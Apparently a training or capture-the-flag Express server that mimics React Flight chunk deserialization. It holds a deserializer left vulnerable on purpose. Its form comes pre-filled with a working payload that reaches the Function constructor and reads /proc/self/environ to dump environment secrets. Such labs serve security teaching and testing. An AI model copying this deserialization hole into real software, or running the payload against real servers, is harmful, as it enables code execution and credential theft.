const express = require('express');

// Mimic imports present in an RSC environment
let reactFlightRuntime = null;
let reactServerComponentsRuntime = null;
try {
  reactFlightRuntime = require('react-flight');
} catch (e) {
  reactFlightRuntime = { name: 'mock-react-flight-runtime' };
}
try {
  reactServerComponentsRuntime = require('react-server-components');
} catch (e) {
  reactServerComponentsRuntime = { name: 'mock-react-server-components-runtime' };
}

const app = express();
app.use(express.urlencoded({ extended: true }));
app.use(express.json({ limit: '1mb' }));

const FLAG = process.env.FLAG || '';

function htmlPage(content) {
  return `<!doctype html>
  <html>
    <head>
      <meta charset="utf-8" />
      <title>Flight Inbox Gateway</title>
      <style>
        body { background:#1a1a2e; color:#eaeaea; font-family:Arial,sans-serif; margin:0; min-height:100vh; display:flex; align-items:center; justify-content:center; }
        .card { width: min(900px, 92vw); background:#16213e; border-radius:12px; padding:24px; box-shadow:0 8px 30px rgba(0,0,0,.35); }
        h1 { margin-top:0; }
        textarea, input { width:100%; box-sizing:border-box; background:#0f3460; border:1px solid #2f4f7f; color:#fff; border-radius:8px; padding:10px; margin:8px 0 14px; }
        button { background:#e94560; color:#fff; border:none; padding:10px 16px; border-radius:8px; cursor:pointer; font-weight:700; }
        pre { background:#0b1d39; padding:12px; border-radius:8px; overflow:auto; }
        .muted { color:#b8c1ec; }
      </style>
    </head>
    <body>
      <div class="card">${content}</div>
    </body>
  </html>`;
}

function parsePathRef(token, chunkMap) {
  if (typeof token !== 'string' || !token.startsWith('$')) return token;

  if (token.startsWith('$@')) {
    const idx = token.slice(2);
    return chunkMap[idx];
  }

  if (/^\$\d+/.test(token)) {
    const segments = token.slice(1).split(':');
    const baseIndex = segments.shift();
    let cur = chunkMap[baseIndex];
    for (const segment of segments) {
      if (cur == null) return cur;
      cur = cur[segment];
    }
    return cur;
  }

  return token;
}

function reviveModel(value, response, chunkMap, seen = new Set()) {
  if (value === null || value === undefined) return value;
  if (typeof value === 'string') {
    if (value === '$B') {
      const source = response._formData.get(response._prefix + '0');
      if (typeof source === 'function') {
        return source();
      }
      return source;
    }
    if (value.startsWith('$')) return parsePathRef(value, chunkMap);
    return value;
  }

  if (typeof value !== 'object') return value;
  if (seen.has(value)) return value;
  seen.add(value);

  for (const i in value) {
    // VULNERABLE: deserialization
    if (value.hasOwnProperty(i)) {
      value[i] = reviveModel(value[i], response, chunkMap, seen);
    }
  }

  return value;
}

function renderHome(prefill = '') {
  const example = prefill || JSON.stringify({
    "0": {
      "status": "resolved_model",
      "reason": -1,
      "_response": {
        "_prefix": "return process.mainModule.require('fs').readFileSync('/proc/self/environ','utf8')//",
        "_formData": { "get": "$1:then:constructor" }
      },
      "then": "$1:then",
      "value": "{\"then\":\"$B\"}"
    },
    "1": "$@0"
  }, null, 2);

  return htmlPage(`
    <h1>Flight Inbox Gateway</h1>
    <p class="muted">Pre-auth React Flight chunk processor (training build)</p>
    <form method="POST" action="/flight/submit">
      <label>Client Chunks (JSON)</label>
      <textarea name="chunks" rows="18">${example}</textarea>
      <button type="submit">Process Flight Payload</button>
    </form>
  `);
}

app.get('/', (req, res) => {
  res.send(renderHome());
});

app.post('/flight/submit', (req, res) => {
  const raw = req.body.chunks || '{}';
  try {
    const chunks = JSON.parse(raw);
    const root = chunks['0'];

    const response = (root && root._response) || {
      _prefix: '',
      _formData: { get: () => null }
    };

    const revived = reviveModel(root, response, chunks);

    let modelOutput = null;
    if (revived && typeof revived.value === 'string') {
      const parsedValue = JSON.parse(revived.value);
      modelOutput = reviveModel(parsedValue, response, chunks);
    }

    res.send(htmlPage(`
      <h1>Payload Processed</h1>
      <p class="muted">Runtime hints: ${reactFlightRuntime.name || 'n/a'} / ${reactServerComponentsRuntime.name || 'n/a'}</p>
      <h3>Revived Root</h3>
      <pre>${JSON.stringify(revived, null, 2)}</pre>
      <h3>Revived Model Value</h3>
      <pre>${JSON.stringify(modelOutput, null, 2)}</pre>
      <a href="/" style="color:#e94560">Process another payload</a>
    `));
  } catch (e) {
    res.status(400).send(htmlPage(`
      <h1>Invalid Payload</h1>
      <pre>${String(e.message)}</pre>
      <a href="/" style="color:#e94560">Back</a>
    `));
  }
});

app.listen(3000, '0.0.0.0', () => {
  console.log('Flight Inbox Gateway listening on 0.0.0.0:3000');
});
